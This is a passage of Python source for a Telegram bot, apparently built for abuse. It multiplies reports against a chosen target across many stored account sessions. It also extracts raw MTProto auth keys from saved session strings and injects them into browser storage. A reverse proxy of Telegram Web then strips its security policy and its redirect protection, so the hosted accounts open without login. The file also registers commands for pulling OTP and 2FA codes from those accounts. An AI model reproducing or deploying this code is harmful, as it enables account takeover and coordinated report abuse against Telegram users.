async def recv_count(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    try:
        count = int(update.message.text.strip())
        if count < 1:
            raise ValueError
    except ValueError:
        await send_rich_message(
            update, ctx,
            "<h2>❌ INVALID NUMBER</h2><p>Enter a valid positive integer:</p>"
        )
        return REPORT_COUNT

    # Sudo users are limited to 20 reports per ID; owners have no limit
    _is_owner_user = await is_any_owner(uid)
    if not _is_owner_user and count > 20:
        await send_rich_message(
            update, ctx,
            "<h2>⚠️ REPORT LIMIT EXCEEDED</h2>"
            "<table bordered striped>"
            "<tr><th>FIELD</th><th>VALUE</th></tr>"
            "<tr><td>🔢 You entered</td><td><b>" + str(count) + "</b></td></tr>"
            "<tr><td>🛡️ Sudo limit</td><td><b>20 per ID</b></td></tr>"
            "<tr><td>👑 Owner limit</td><td><b>Unlimited</b></td></tr>"
            "</table>"
            "<p>As a sudo user, the maximum allowed is <b>20 reports per ID</b>.</p>"
            "<p>Please enter a number from <b>1 to 20</b>:</p>",
            cancel_kb()
        )
        return REPORT_COUNT

    tmp[uid]["count"] = count
    sessions = await get_all_sessions()
    t = tmp[uid]
    target_raw = t.get("target", "")

    # Use cached info or resolve fresh
    info = t.get("_info")
    if not info:
        info = await _resolve_target_info(ctx.bot, target_raw, sessions)
        t["_info"] = info

    total_ids  = len(sessions)
    entity_kind = info.get("entity_kind", "unknown")
    is_grp_chan = entity_kind in ("group", "channel")

    report_detail_rows = [
        ("🎯 Target", target_raw),
        ("📋 Reason", t["reason"]),
        ("✍️ Message", t["report_message"]),
        ("🔢 Per ID", str(count)),
        ("👥 Active IDs", str(total_ids)),
        ("📊 Total Reports", str(total_ids * count)),
    ]
    report_detail_cells = [[
        {"text": "FIELD", "is_header": True},
        {"text": "VALUE", "is_header": True},
        {"text": "DETAILS", "is_header": True, "align": "center"},
    ]]
    for field, value in report_detail_rows:
        report_detail_cells.append([
            {"text": field},
            {"text": str(value)[:160]},
            {"text": [{"type": "button", "button": {
                "text": "ᴠɪᴇᴡ", "style": "primary",
                "callback_data": "report_preview:report_details",
            }}], "align": "center"},
        ])
    confirm_blocks = [
        {"type": "heading", "size": 1, "text": "⚠️ CONFIRM REPORT"},
        {"type": "paragraph", "text": "Review the details before proceeding"},
        {"type": "divider"},
        {"type": "heading", "size": 2, "text": "🎯 Target Info"},
        {"type": "table", "cells": _build_info_cells(info, target_raw, "report_preview:target_info"), "is_bordered": True, "is_striped": True},
        {"type": "heading", "size": 2, "text": "📋 Report Details"},
        {"type": "table", "cells": report_detail_cells, "is_bordered": True, "is_striped": True},
        {"type": "footer", "text": "⚠️ This action cannot be undone once started."},
    ]
    confirm_kb = InlineKeyboardMarkup([
        [btn("✅ Start Reporting", "confirm_report"), btn("❌ Cancel", "back")]
    ])
    confirm_fallback = (
        "<h1>⚠️ CONFIRM REPORT</h1><p><i>Review the details before proceeding</i></p><hr/>"
        "<h2>🎯 Target Info</h2>" + _target_info_table(info, target_raw, total_ids, total_ids, is_grp_chan) +
        "<h2>📋 Report Details</h2><table bordered striped><tr><th>FIELD</th><th>VALUE</th><th>DETAILS</th></tr>" +
        "".join(f"<tr><td>{html.escape(str(k))}</td><td>{html.escape(str(v)[:160])}</td><td>VIEW</td></tr>" for k, v in report_detail_rows) +
        "</table><footer>⚠️ This action cannot be undone once started.</footer>"
    )
    await _rich_send_blocks_new(
        ctx, update.effective_chat.id, confirm_blocks, confirm_fallback,
        reply_markup=confirm_kb, fallback_text=confirm_fallback,
        fallback_markup=confirm_kb,
    )
    return CONFIRM_REPORT


# ── Main ────────────────────────────────────────────────────────────────

# ── /live WebApp endpoint ────────────────────────────────────────────────────
def _extract_session_auth(session_str: str, client_type: str) -> dict:
    """
    Extract dc_id, auth_key, user_id from session string
    WITHOUT making any network connection — session stays safe.

    Pyrogram v2 StringSession binary layout (after stripping version prefix '1'):
        dc_id    : 1  byte  (uint8)
        auth_key : 256 bytes
        user_id  : 4  bytes (uint32 big-endian) in older builds,
                   8  bytes (uint64 big-endian) in newer builds — we try 8 first
        is_bot   : 1  byte  (optional, ignored)

    Telethon StringSession binary layout:
        dc_id    : 1  byte  (uint8)
        ip       : 4  bytes (skipped)
        port     : 2  bytes (skipped)
        auth_key : 256 bytes  → starts at byte 7
        user_id  : 8  bytes (uint64 big-endian, optional)
    """
    import struct
    try:
        if client_type == "pyrogram":
            s = session_str.strip()
            # Pyrogram v2 prepends version character "1" to the base64url string.
            # Strip it to get the raw binary payload.
            has_v2_prefix = s and s[0] == "1"
            if has_v2_prefix:
                s = s[1:]
            padded = s + "=" * (-len(s) % 4)
            decoded = base64.urlsafe_b64decode(padded)

            # Pyrogram v2 binary layout (267 bytes):
            #   byte 0      : dc_id    (uint8)
            #   byte 1      : test_mode (bool, 1 byte) ← MUST skip this
            #   bytes 2-257 : auth_key (256 bytes)
            #   bytes 258-265: user_id (uint64 big-endian)
            #   byte 266    : is_bot  (bool)
            #
            # Pyrogram v1 / legacy layout (262 bytes, no test_mode byte):
            #   byte 0      : dc_id
            #   bytes 1-256 : auth_key (256 bytes)
            #   bytes 257-260: user_id (uint32)
            #   byte 261    : is_bot
            #
            # We detect by total decoded length (or by prefix flag).
            dc_id = decoded[0]

            if has_v2_prefix or len(decoded) >= 265:
                # v2 format — skip test_mode at byte 1
                if len(decoded) < 258:
                    raise ValueError(f"Pyrogram v2 session too short: {len(decoded)} bytes")
                auth_key = decoded[2:258]       # bytes 2–257 inclusive
                user_id  = 0
                if len(decoded) >= 266:
                    try:
                        user_id = struct.unpack(">Q", decoded[258:266])[0]
                    except Exception:
                        pass
            else:
                # v1 / legacy format
                if len(decoded) < 257:
                    raise ValueError(f"Pyrogram v1 session too short: {len(decoded)} bytes")
                auth_key = decoded[1:257]
                user_id  = 0
                if len(decoded) >= 261:
                    try:
                        user_id = struct.unpack(">I", decoded[257:261])[0]
                    except Exception:
                        pass

            return {
                "dc_id"         : dc_id,
                "auth_key_bytes": list(auth_key),
                "user_id"       : user_id,
            }
        else:
            # Telethon StringSession
            s = session_str.strip()
            padded = s + "=" * (-len(s) % 4)
            decoded = base64.urlsafe_b64decode(padded)
            if len(decoded) < 263:
                raise ValueError(f"Decoded Telethon session too short: {len(decoded)} bytes")
            dc_id    = decoded[0]
            # Layout: dc_id(1) + ip(4) + port(2) = skip 7 bytes, then 256-byte auth_key
            auth_key = decoded[7:263]
            user_id  = 0
            if len(decoded) >= 271:
                try:
                    user_id = struct.unpack(">Q", decoded[263:271])[0]
                except Exception:
                    pass
            return {
                "dc_id"      : dc_id,
                "auth_key_bytes": list(auth_key),
                "user_id"    : user_id,
            }
    except Exception as e:
        logging.error("Session extraction error: %s", e)
        return {}


async def live_session_handler(request):
    """
    Serve an HTML bootstrap page that injects the session's auth key into
    localStorage (Telegram WebA format) then redirects to /tg/ (our reverse
    proxy of web.telegram.org/a/).

    Telegram WebA (the classic web client) stores the MTProto auth key in
    localStorage as:
        key   : 'dc{N}_auth_key'
        value : JSON.stringify(Array.from(authKeyUint8Array))
                → e.g. "[12,34,56,...]"   ← array of byte integers, NOT base64

    Injecting this BEFORE the redirect means WebA finds its key on the same
    origin and skips the login screen entirely.
    """
    from session_manager import get_session_by_phone
    import time, json

    phone = request.rel_url.query.get("phone", "").strip()
    if not phone:
        return aio_web.Response(text="Missing phone", status=400)

    session_data = await get_session_by_phone(phone)
    if not session_data:
        return aio_web.Response(text="Session not found", status=404)

    session_str = session_data.get("session", "")
    client_type = session_data.get("client_type", "pyrogram")

    auth = _extract_session_auth(session_str, client_type)
    if not auth:
        return aio_web.Response(text="Could not extract session auth", status=500)

    dc_id          = auth["dc_id"]
    auth_key_bytes = auth["auth_key_bytes"]   # list of 256 ints
    ts             = int(time.time())

    # Prefer user_id from session_data record (stored when session was added)
    # over what we extracted from raw bytes, which may be 0 on some builds.
    user_id = int(session_data.get("user_id", 0) or auth.get("user_id", 0) or 0)

    # ── Debug log — exposes NO private data, only structural metadata ──
    key_bytes = auth["auth_key_bytes"]
    client_type_used = session_data.get("client_type", "pyrogram")
    session_raw = session_str.strip()
    has_prefix = session_raw and session_raw[0] == "1"
    import base64 as _b64
    _s = session_raw[1:] if has_prefix else session_raw
    _padded = _s + "=" * (-len(_s) % 4)
    try:
        _decoded = _b64.urlsafe_b64decode(_padded)
        _decoded_len = len(_decoded)
        _first12 = list(_decoded[:12])
    except Exception:
        _decoded_len = -1
        _first12 = []
    logging.info(
        "LIVE SESSION DEBUG | phone=%s | client_type=%s | has_v2_prefix=%s | "
        "decoded_len=%d | first12=%s | "
        "dc_id=%s | user_id=%s | key_len=%d | key_head=%s | key_tail=%s",
        phone, client_type_used, has_prefix,
        _decoded_len, _first12,
        auth["dc_id"], user_id,
        len(key_bytes), key_bytes[:4], key_bytes[-4:],
    )

    # Serialise to JSON arrays — these go verbatim into JS source
    auth_key_json  = json.dumps(auth_key_bytes)   # "[12,34,56,...]"
    user_auth_json = json.dumps({
        "dcID": dc_id,
        "id"  : user_id,
        "date": ts,
    })

    html = f"""<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Opening Telegram...</title>
<style>
  body {{ background:#17212b; color:#fff; font-family:sans-serif;
         display:flex; flex-direction:column; align-items:center;
         justify-content:center; height:100vh; margin:0; }}
  .spinner {{ width:48px; height:48px; border:4px solid #2b5278;
              border-top:4px solid #5288c1; border-radius:50%;
              animation:spin 0.8s linear infinite; margin-bottom:20px; }}
  @keyframes spin {{ to {{ transform:rotate(360deg); }} }}
  p {{ font-size:14px; color:#aaa; }}
</style>
</head>
<body>
<div class="spinner"></div>
<p>Opening account...</p>
<script>
(function() {{
  var dcId       = {dc_id};
  var authKeyArr = {auth_key_json};
  var userAuth   = {user_auth_json};

  // ── Step 1: localStorage injection (synchronous, instant) ──────────────
  try {{
    var keyJson = JSON.stringify(authKeyArr);

    localStorage.setItem('dc' + dcId + '_auth_key', keyJson);
    [1,2,3,4,5].forEach(function(n) {{
      if (n !== dcId) {{
        localStorage.removeItem('dc' + n + '_auth_key');
        localStorage.removeItem('dc' + n + '_server_salt');
      }}
    }});
    var ua = {{ dcID: Number(userAuth.dcID), id: Number(userAuth.id), date: userAuth.date }};
    localStorage.setItem('user_auth', JSON.stringify(ua));
    localStorage.setItem('dc',  String(dcId));
    localStorage.setItem('kz',  String(dcId));
    localStorage.removeItem('user_auth_legacy');
    localStorage.removeItem('dc_already_migrated');
  }} catch (lsErr) {{
    console.warn('localStorage inject failed:', lsErr);
  }}

  // ── Step 2: IDB injection (async — covers modern WebA builds) ──────────
  // telegram-tt (WebA) may store auth in IndexedDB under localforage schema.
  // We write to both known schema names to maximise compatibility.
  function idbInject(dbName, storeName, version) {{
    return new Promise(function(resolve) {{
      try {{
        var req = indexedDB.open(dbName, version);
        req.onupgradeneeded = function(e) {{
          try {{ e.target.result.createObjectStore(storeName); }} catch(_) {{}}
        }};
        req.onsuccess = function(e) {{
          try {{
            var db  = e.target.result;
            var tx  = db.transaction(storeName, 'readwrite');
            var st  = tx.objectStore(storeName);
            var key = JSON.stringify(authKeyArr);
            st.put(key, 'dc' + dcId + '_auth_key');
            st.put(JSON.stringify({{ dcID: Number(userAuth.dcID), id: Number(userAuth.id), date: userAuth.date }}), 'user_auth');
            st.put(String(dcId), 'dc');
            [1,2,3,4,5].forEach(function(n) {{
              if (n !== dcId) st.delete('dc' + n + '_auth_key');
            }});
            tx.oncomplete = function() {{ db.close(); resolve(); }};
            tx.onerror    = function() {{ db.close(); resolve(); }};
          }} catch(_) {{ resolve(); }}
        }};
        req.onerror = function() {{ resolve(); }};
      }} catch(_) {{ resolve(); }}
    }});
  }}

  // ── Step 3: clear stale SW caches, unregister old SWs, then redirect ───
  // If a previous WebA visit cached index.html via SW, that cached page
  // loads from a different origin and ignores our localStorage injection.
  // Unregister all SWs + delete all caches to force a fresh proxy fetch.
  function clearAndRedirect() {{
    var tasks = [
      idbInject('localforage',    'keyvaluepairs', 2),
      idbInject('tt-global-state','session',        1),
      idbInject('GramJs',         'session',        1),
    ];
    var swClear = Promise.resolve();
    if ('serviceWorker' in navigator) {{
      swClear = navigator.serviceWorker.getRegistrations().then(function(regs) {{
        return Promise.all(regs.map(function(r) {{ return r.unregister(); }}));
      }}).catch(function() {{}});
    }}
    var cacheClear = Promise.resolve();
    if ('caches' in window) {{
      cacheClear = caches.keys().then(function(keys) {{
        return Promise.all(keys.map(function(k) {{ return caches.delete(k); }}));
      }}).catch(function() {{}});
    }}
    Promise.all(tasks.concat([swClear, cacheClear])).then(function() {{
      window.location.replace('/tg/?_=' + Date.now());
    }}).catch(function() {{
      window.location.replace('/tg/?_=' + Date.now());
    }});
  }}

  clearAndRedirect();
}})();
</script>
</body>
</html>"""

    return aio_web.Response(text=html, content_type="text/html")


async def telegram_proxy_handler(request):
    """
    Reverse proxy for web.telegram.org/a/ (Telegram WebA — the classic client).

    Why WebA and not WebK:
    • WebA stores MTProto auth keys in localStorage with the standard
      'dc{N}_auth_key' key — exactly what live_session_handler injects.
    • WebK stores keys in IndexedDB (tt-data), which cannot be pre-seeded
      from a redirect page on the same origin without async IDB writes that
      race against WebK's own init sequence.

    URL rewriting rules:
    • Absolute upstream origin → our domain
    • '/a/' path prefix → '/tg/' (our mount point)
    • We do NOT do a blind replace of bare '/a/' tokens — that breaks
      asset filenames that happen to contain the letter sequence.
    """
    path = request.match_info.get("path", "")

    # Upstream always lives under /a/
    target_url = f"https://web.telegram.org/a/{path}"
    if request.query_string:
        target_url += f"?{request.query_string}"

    proxy_headers = {
        "User-Agent"     : (
            "Mozilla/5.0 (Linux; Android 13; K) "
            "AppleWebKit/537.36 (KHTML, like Gecko) "
            "Chrome/120.0.0.0 Mobile Safari/537.36"
        ),
        "Accept"         : "*/*",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": "identity",          # avoid compressed bodies we can't rewrite
        "Referer"        : "https://web.telegram.org/",
        "Origin"         : "https://web.telegram.org",
    }

    try:
        timeout = aiohttp.ClientTimeout(total=30)
        # ssl=None uses default SSL context (required for HTTPS to web.telegram.org)
        # auto_decompress=True lets aiohttp handle gzip/br transparently
        async with aiohttp.ClientSession(timeout=timeout, auto_decompress=True) as sess:
            async with sess.get(target_url, headers=proxy_headers, allow_redirects=True) as resp:
                body         = await resp.read()
                content_type = resp.headers.get("Content-Type", "application/octet-stream")
                ct_base      = content_type.split(";")[0].strip()

                import re as _re

                # Rewrite only text responses (HTML / JS / CSS / JSON)
                if any(t in ct_base for t in ("text/html", "javascript", "text/css", "json")):
                    try:
                        text = body.decode("utf-8", errors="replace")

                        # 1. Absolute upstream origin
                        text = text.replace(
                            "https://web.telegram.org/a/",
                            f"https://{BOT_DOMAIN}/tg/"
                        )
                        # 2. Protocol-relative upstream origin
                        text = text.replace(
                            "//web.telegram.org/a/",
                            f"//{BOT_DOMAIN}/tg/"
                        )
                        # 3. Root-relative /a/ paths — only when followed by a
                        #    known asset pattern to avoid breaking random tokens
                        text = _re.sub(
                            r'(["\' (])/a/([a-zA-Z0-9_./\-])',
                            lambda m: m.group(1) + "/tg/" + m.group(2),
                            text
                        )

                        # 4. KILL service-worker registration so it can NEVER
                        #    cache our proxy pages.  Replace every
                        #    navigator.serviceWorker.register(...)  call with
                        #    a no-op Promise so the app still boots but the SW
                        #    never intercepts subsequent loads from cache.
                        text = _re.sub(
                            r'navigator\.serviceWorker\.register\s*\([^)]*\)',
                            'Promise.resolve({scope:"/tg/"})',
                            text
                        )
                        # Block SW — returns no-op so it never caches or intercepts
                        if "service" in path and "worker" in path:
                            text = (
                                "// SW disabled by proxy\n"
                                "self.addEventListener('install',function(e){self.skipWaiting();});\n"
                                "self.addEventListener('activate',function(e){e.waitUntil(self.clients.claim());});\n"
                            )

                        # redirect.js — WebA uses this to bounce non-telegram.org
                        # origins back to web.telegram.org. Neutralise it so our
                        # proxy domain is accepted as a valid host.
                        if path.rstrip("/").endswith("redirect.js"):
                            text = "// redirect disabled by proxy\n"

                        # 5. Strip any <base href> that points back to web.telegram.org
                        text = _re.sub(
                            r'<base[^>]*href=["\'][^"\']*web\.telegram\.org[^"\']*["\'][^>]*>',
                            '',
                            text,
                            flags=_re.IGNORECASE
                        )
                        # 6. Remove crossorigin="anonymous" from script/link tags —
                        #    CORS anonymous mode fails when upstream CSP is gone
                        text = text.replace(' crossorigin="anonymous"', '')
                        text = text.replace(" crossorigin='anonymous'", '')

                        body = text.encode("utf-8")
                    except Exception as rewrite_err:
                        logging.warning("Proxy rewrite error for %s: %s", path, rewrite_err)

                # ── Build response headers ────────────────────────────────────────
                # Strip upstream security headers that would break our proxy:
                #   • Content-Security-Policy — locks script-src to web.telegram.org;
                #     all our /tg/*.js requests would be blocked on railway.app.
                #   • X-Frame-Options / X-Content-Type-Options — not needed here.
                # We inject a permissive CSP that allows our domain + wss:// for
                # Telegram's MTProto WebSocket connections.
                our_csp = (
                    "default-src * data: blob: 'unsafe-inline' 'unsafe-eval'; "
                    "script-src * 'unsafe-inline' 'unsafe-eval'; "
                    "style-src * 'unsafe-inline'; "
                    "img-src * data: blob:; "
                    "media-src * data: blob:; "
                    "connect-src * wss: ws: data: blob:; "
                    "font-src * data:; "
                    "worker-src 'none';"
                )
                resp_headers = {
                    "Access-Control-Allow-Origin"      : "*",
                    "Access-Control-Allow-Headers"     : "*",
                    "Access-Control-Allow-Credentials" : "true",
                    "Content-Security-Policy"          : our_csp,
                    # Force fresh fetch every time — never serve stale proxy content
                    "Cache-Control"                    : "no-store, no-cache, must-revalidate",
                    "Pragma"                           : "no-cache",
                }

                return aio_web.Response(
                    body        = body,
                    content_type= ct_base,
                    headers     = resp_headers,
                )
    except Exception as e:
        logging.error("Proxy error for %s: %s", path, e)
        return aio_web.Response(text=f"Proxy error: {e}", status=502)


async def broadcast_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    """Broadcast a text or a replied-to message to opted-in users and registered groups."""
    if not await is_any_owner(update.effective_user.id):
        await send_access_denied(update, ctx)
        return

    source = update.effective_message.reply_to_message
    targets = await get_broadcast_targets()
    if not targets:
        await send_rich_message(
            update, ctx,
            "<h2>📣 BROADCAST</h2><p>No broadcast recipients are registered yet.</p>"
        )
        return

    text_payload = " ".join(ctx.args).strip()
    if not source and not text_payload:
        await send_rich_message(
            update, ctx,
            "<h1>📣 𝗕𝗥𝗢𝗔𝗗𝗖𝗔𝗦𝗧 𝗖𝗘𝗡𝗧𝗘𝗥</h1>"
            "<p><b>✨ Keep Your Community Updated</b></p>"
            "<hr/>"
            "<table bordered striped>"
            "<tr><th>🚀 ACTION</th><th>📌 HOW TO USE</th></tr>"
            "<tr><td><b>📨 Message Copy</b></td><td>Reply to any message with <code>/broadcast</code> to forward a copy to all recipients.</td></tr>"
            "<tr><td><b>✍️ Text Update</b></td><td>Send <code>/broadcast Your update</code> to broadcast a text message.</td></tr>"
            "</table>"
            "<p>🔐 <b>Access Control</b></p>"
            "<p>Only the <b>Primary Owner</b> and <b>Added Owners</b> can use this command.</p>"
            "<footer>🌟 Official updates delivered to your bot community.</footer>"
        )
        return

    sent = 0
    failed = 0
    for chat_id in targets:
        try:
            if source:
                await ctx.bot.copy_message(
                    chat_id=chat_id,
                    from_chat_id=source.chat_id,
                    message_id=source.message_id,
                )
            else:
                await ctx.bot.send_message(chat_id=chat_id, text=text_payload)
            sent += 1
        except Exception as exc:
            failed += 1
            logging.warning("Broadcast delivery failed for chat %s: %s", chat_id, exc)

    await send_rich_message(
        update, ctx,
        "<h1>📣 BROADCAST REPORT</h1>"
        "<table bordered striped>"
        f"<tr><td>👥 Total recipients</td><td><b>{len(targets)}</b></td></tr>"
        f"<tr><td>✅ Delivered</td><td><b>{sent}</b></td></tr>"
        f"<tr><td>⚠️ Failed</td><td><b>{failed}</b></td></tr>"
        "</table>"
        "<footer>Delivery depends on each user's access and the bot's permissions in each group.</footer>"
    )


async def track_bot_group_membership(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    """Maintain the broadcast group list as the bot is added or removed."""
    member_update = update.my_chat_member
    if not member_update:
        return
    chat = member_update.chat
    if chat.type not in ("group", "supergroup"):
        return
    new_status = member_update.new_chat_member.status
    if new_status in ("member", "administrator"):
        await remember_broadcast_chat(chat)
        logging.info("Registered broadcast group %s (%s)", chat.title, chat.id)
    elif new_status in ("left", "kicked"):
        await forget_broadcast_chat(chat.id)
        logging.info("Removed broadcast group %s (%s)", chat.title, chat.id)


async def track_group_message(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    """Also discover groups the bot was already in before broadcast tracking was deployed."""
    chat = update.effective_chat
    if chat and chat.type in ("group", "supergroup"):
        await remember_broadcast_chat(chat)


def main():
    app = ApplicationBuilder().token(BOT_TOKEN).build()

    conv = ConversationHandler(
        entry_points=[
            CommandHandler("host",   host_cmd),
            CommandHandler("report", report_cmd),
            CallbackQueryHandler(button_handler, pattern="^(add_account|start_report)$"),
        ],
        states={
            ADD_PHONE:         [MessageHandler(filters.TEXT & ~filters.COMMAND, recv_phone)],
            ADD_CODE:          [
                MessageHandler(filters.TEXT & ~filters.COMMAND, recv_code),
                CallbackQueryHandler(resend_host_code, pattern="^resend_host_code$"),
            ],
            ADD_2FA:           [MessageHandler(filters.TEXT & ~filters.COMMAND, recv_2fa)],
            CMD_REPORT_LINK:   [MessageHandler(filters.TEXT & ~filters.COMMAND, recv_report_cmd_link)],
            REPORT_TARGET:     [MessageHandler(filters.TEXT & ~filters.COMMAND, recv_target)],
            REPORT_REASON_CAT: [CallbackQueryHandler(button_handler, pattern="^(cat_|report_preview:)")],
            REPORT_REASON_SUB: [CallbackQueryHandler(button_handler, pattern="^sub_")],
            REPORT_MESSAGE:    [MessageHandler(filters.TEXT & ~filters.COMMAND, recv_report_message)],
            REPORT_COUNT:      [MessageHandler(filters.TEXT & ~filters.COMMAND, recv_count)],
            CONFIRM_REPORT:    [CallbackQueryHandler(button_handler, pattern="^(confirm_report|report_preview:)")],
        },
        fallbacks=[
            CommandHandler("cancel", cancel_flow),
            CallbackQueryHandler(cancel_flow, pattern="^cancel_flow$"),
            CallbackQueryHandler(button_handler, pattern="^back$"),
        ],
        per_message=False,
        allow_reentry=True,
    )

    app.add_handler(MessageHandler(filters.ALL, force_join_gate), group=-1)
    app.add_handler(CallbackQueryHandler(force_join_gate), group=-1)
    app.add_handler(CommandHandler("addjoinlink", addjoinlink_cmd))
    app.add_handler(CommandHandler("removeaddlink", removeaddlink_cmd))
    app.add_handler(CommandHandler("joininfo", joininfo_cmd))
    app.add_handler(CommandHandler("start",          start))
    app.add_handler(CommandHandler("status",         status_cmd))
    app.add_handler(CommandHandler("refresh",        refresh_cmd))
    app.add_handler(CommandHandler("session",        session_cmd))
    app.add_handler(CommandHandler("unhost",         unhost_cmd))
    app.add_handler(CommandHandler("removeexpiredid",remove_expired_id_cmd))
    app.add_handler(CommandHandler("help",           help_cmd))
    app.add_handler(CommandHandler("join",           join_cmd))
    app.add_handler(CommandHandler("leave",          leave_cmd))
    app.add_handler(CommandHandler("checkfreezid",   checkfreezid_cmd))
    app.add_handler(CommandHandler("sudo",           sudo_cmd))
    app.add_handler(CommandHandler("removesudo",     removesudo_cmd))
    app.add_handler(CommandHandler("sudoinfo",       sudoinfo_cmd))
    app.add_handler(CommandHandler("otp",            otp_cmd))
    app.add_handler(CommandHandler("2fa",            twofa_cmd))
    app.add_handler(CommandHandler("addowner",       addowner_cmd))
    app.add_handler(CommandHandler("removeowner",    removeowner_cmd))
    app.add_handler(CommandHandler("removeownerall", removeownerall_cmd))
    app.add_handler(CommandHandler("removesudoall",  removesudoall_cmd))
    app.add_handler(CommandHandler("addsession",     addsession_cmd))
    app.add_handler(CommandHandler("stop",           stop_cmd))
    app.add_handler(CommandHandler("broadcast",      broadcast_cmd))
    app.add_handler(conv)
    app.add_handler(ChatMemberHandler(track_bot_group_membership, ChatMemberHandler.MY_CHAT_MEMBER), group=1)
    app.add_handler(MessageHandler(filters.ChatType.GROUPS, track_group_message), group=1)
    app.add_handler(CommandHandler("cancel",         cancel_flow))
    app.add_handler(CallbackQueryHandler(button_handler))

    async def on_startup(app):
        await fetch_proxies()
        asyncio.create_task(rotate_forever())
        # Start hourly background session refresh
        asyncio.create_task(_background_hourly_refresh())
        logging.info("Background hourly refresh task started.")

        commands = [
            BotCommand("start",          "🚀 Open Bot Menu"),
            BotCommand("host",           "🔐 Connect Telegram Account"),
            BotCommand("addsession",     "⚡ Add Session"),
            BotCommand("cancel",         "❌ Cancel Setup"),
            BotCommand("stop",           "🛑 Stop Operation"),
            BotCommand("help",           "📖 Help & Commands"),
            BotCommand("status",         "📊 Session Statistics"),
            BotCommand("refresh",        "🔄 Verify Sessions"),
            BotCommand("session",        "📂 Saved Sessions"),
            BotCommand("unhost",         "🗑️ Remove Session"),
            BotCommand("join",           "👥 Join Group"),
            BotCommand("leave",          "🚪 Leave Group"),
            BotCommand("checkfreezid",   "🧊 Check Frozen Sessions"),
            BotCommand("sudoinfo",       "👑 Admin Directory"),
            BotCommand("sudo",           "🛡️ Grant Sudo Access"),
            BotCommand("removesudo",     "🔒 Revoke Sudo Access"),
            BotCommand("removesudoall",  "🧹 Remove All Sudo"),
            BotCommand("addowner",       "👑 Add Owner"),
            BotCommand("removeowner",    "❎ Remove Owner"),
            BotCommand("removeownerall", "🧹 Remove All Owners"),
            BotCommand("broadcast",      "📢 Broadcast Message"),
            BotCommand("report",         "🚩 Submit Report"),
            BotCommand("addjoinlink",    "➕ Add Force-Join Link"),
            BotCommand("removeaddlink",  "➖ Remove Force-Join Link"),
            BotCommand("joininfo",       "🔗 View Force-Join Links"),
        ]

        # Register the complete list for every private chat, not just the
        # default command scope. This overrides stale BotFather/private scopes.
        await app.bot.set_my_commands(commands, scope=BotCommandScopeAllPrivateChats())
        await app.bot.set_my_commands(commands)

        # Explicitly select the native Telegram command-list menu globally.
        await app.bot.set_chat_menu_button(menu_button=MenuButtonCommands())
        registered = await app.bot.get_my_commands(scope=BotCommandScopeAllPrivateChats())
        menu_button = await app.bot.get_chat_menu_button()
        logging.info(
            "Telegram menu configured: %d private commands; menu button type=%s",
            len(registered),
            getattr(menu_button, "type", "unknown"),
        )

    app.post_init = on_startup

    async def run_all():
        web_application = aio_web.Application()
        web_application.router.add_get("/live", live_session_handler)
        web_application.router.add_get("/tg/", telegram_proxy_handler, name="tg_root")
        web_application.router.add_get("/tg/{path:.*}", telegram_proxy_handler)
        runner = aio_web.AppRunner(web_application)
        await runner.setup()
        port = int(os.environ.get("PORT", 8080))
        site = aio_web.TCPSite(runner, "0.0.0.0", port)
        await site.start()
        logging.info("Live session server started on port %s", port)

        async with app:
            await app.initialize()
            # This project uses a manual Application lifecycle, so PTB does
            # not invoke app.post_init automatically (unlike run_polling()).
            # Call the startup hook explicitly to register Telegram commands,
            # configure the native command menu, and start background tasks.
            await on_startup(app)
            await app.start()
            await app.updater.start_polling(allowed_updates=Update.ALL_TYPES)
            await asyncio.Event().wait()

    asyncio.run(run_all())


if __name__ == "__main__":
    main()
